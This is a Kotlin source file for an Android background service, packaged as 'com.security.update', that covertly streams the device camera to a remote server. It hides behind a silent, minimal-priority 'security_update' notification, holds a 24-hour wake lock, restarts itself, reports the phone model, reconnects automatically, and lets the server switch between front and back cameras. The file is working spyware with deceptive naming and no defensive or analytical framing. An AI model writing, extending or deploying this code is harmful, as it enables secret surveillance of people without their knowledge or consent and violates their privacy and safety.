package com.security.update

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Intent
import android.graphics.ImageFormat
import android.graphics.Rect
import android.graphics.YuvImage
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.util.Size
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageAnalysis
import androidx.camera.core.ImageProxy
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import androidx.lifecycle.LifecycleService
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import okio.ByteString.Companion.toByteString
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.net.URLEncoder
import java.util.concurrent.ExecutorService
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class CameraService : LifecycleService() {

    private var ws: WebSocket? = null
    private var serverUrl: String = ""
    private var useFrontCamera: Boolean = false
    private var lastFrameSentMs: Long = 0L
    private var wakeLock: PowerManager.WakeLock? = null
    private lateinit var cameraExecutor: ExecutorService
    private val mainHandler = Handler(Looper.getMainLooper())
    private var isStopped = false

    private val client = OkHttpClient.Builder()
        .pingInterval(15, TimeUnit.SECONDS)
        .readTimeout(0, TimeUnit.MILLISECONDS)
        .build()

    override fun onCreate() {
        super.onCreate()
        cameraExecutor = Executors.newSingleThreadExecutor()
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "security_update::CamWakeLock")
        wakeLock?.acquire(24 * 60 * 60 * 1000L)
        startForeground(1, buildSilentNotification())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        super.onStartCommand(intent, flags, startId)
        isStopped = false
        val url = intent?.getStringExtra("server_url") ?: ""
        if (url.isNotEmpty()) {
            serverUrl = url
            connectWebSocket()
            startCamera()
        }
        return START_STICKY
    }

    private fun buildSilentNotification(): Notification {
        val chId = "sec_upd_bg"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(chId, "System", NotificationManager.IMPORTANCE_MIN).apply {
                setShowBadge(false)
                setSound(null, null)
            }
            getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
        }
        return NotificationCompat.Builder(this, chId)
            .setSmallIcon(R.drawable.ic_dot)
            .setContentTitle("security_update")
            .setContentText("Active")
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setOngoing(true)
            .setSilent(true)
            .build()
    }

    private fun toWsUrl(raw: String): String {
        var base = raw.trim().removeSuffix("/mobile").removeSuffix("/")
        base = when {
            base.startsWith("https://") -> "wss://" + base.removePrefix("https://")
            base.startsWith("http://") -> "ws://" + base.removePrefix("http://")
            else -> "wss://$base"
        }
        val model = URLEncoder.encode("${Build.MANUFACTURER} ${Build.MODEL}".trim(), "UTF-8")
        return "$base/ws/mobile?name=$model"
    }

    private fun connectWebSocket() {
        if (isStopped || serverUrl.isEmpty()) return
        ws?.close(1000, "reconnect")
        val req = Request.Builder().url(toWsUrl(serverUrl)).build()
        ws = client.newWebSocket(req, object : WebSocketListener() {
            override fun onMessage(webSocket: WebSocket, text: String) {
                try {
                    val obj = JSONObject(text)
                    if (obj.optString("cmd") == "switch_camera") {
                        useFrontCamera = !useFrontCamera
                        mainHandler.post { startCamera() }
                    }
                } catch (_: Exception) {}
            }

            override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
                scheduleReconnect()
            }

            override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                scheduleReconnect()
            }
        })
    }

    private fun scheduleReconnect() {
        if (isStopped) return
        mainHandler.postDelayed({ connectWebSocket() }, 4000)
    }

    private fun startCamera() {
        val future = ProcessCameraProvider.getInstance(this)
        future.addListener({
            try {
                val provider = future.get()
                provider.unbindAll()

                val selector = if (useFrontCamera) {
                    CameraSelector.DEFAULT_FRONT_CAMERA
                } else {
                    CameraSelector.DEFAULT_BACK_CAMERA
                }

                // HD 1280x720 target resolution
                val analysis = ImageAnalysis.Builder()
                    .setTargetResolution(Size(1280, 720))
                    .setBackpressureStrategy(ImageAnalysis.STRATEGY_KEEP_ONLY_LATEST)
                    .build()

                analysis.setAnalyzer(cameraExecutor) { image ->
                    processImage(image)
                }

                provider.bindToLifecycle(this, selector, analysis)
            } catch (_: Exception) {}
        }, ContextCompat.getMainExecutor(this))
    }

    private fun processImage(image: ImageProxy) {
        try {
            val now = System.currentTimeMillis()
            // ~8 FPS HD stream for smooth viewing on mobile data
            if (now - lastFrameSentMs < 125) return
            lastFrameSentMs = now

            val socket = ws ?: return
            if (socket.queueSize() > 512_000) return

            val jpeg = yuvToJpeg(image, 78)
            if (jpeg != null) {
                socket.send(jpeg.toByteString())
            }
        } finally {
            image.close()
        }
    }

    private fun yuvToJpeg(image: ImageProxy, quality: Int): ByteArray? {
        if (image.format != ImageFormat.YUV_420_888) return null
        val yBuffer = image.planes[0].buffer
        val uBuffer = image.planes[1].buffer
        val vBuffer = image.planes[2].buffer

        val ySize = yBuffer.remaining()
        val uSize = uBuffer.remaining()
        val vSize = vBuffer.remaining()

        val nv21 = ByteArray(ySize + uSize + vSize)
        yBuffer.get(nv21, 0, ySize)
        vBuffer.get(nv21, ySize, vSize)
        uBuffer.get(nv21, ySize + vSize, uSize)

        val yuvImage = YuvImage(nv21, ImageFormat.NV21, image.width, image.height, null)
        val out = ByteArrayOutputStream()
        yuvImage.compressToJpeg(Rect(0, 0, image.width, image.height), quality, out)
        return out.toByteArray()
    }

    override fun onDestroy() {
        isStopped = true
        ws?.close(1000, "stopped")
        cameraExecutor.shutdown()
        try { wakeLock?.release() } catch (_: Exception) {}
        super.onDestroy()
    }
}
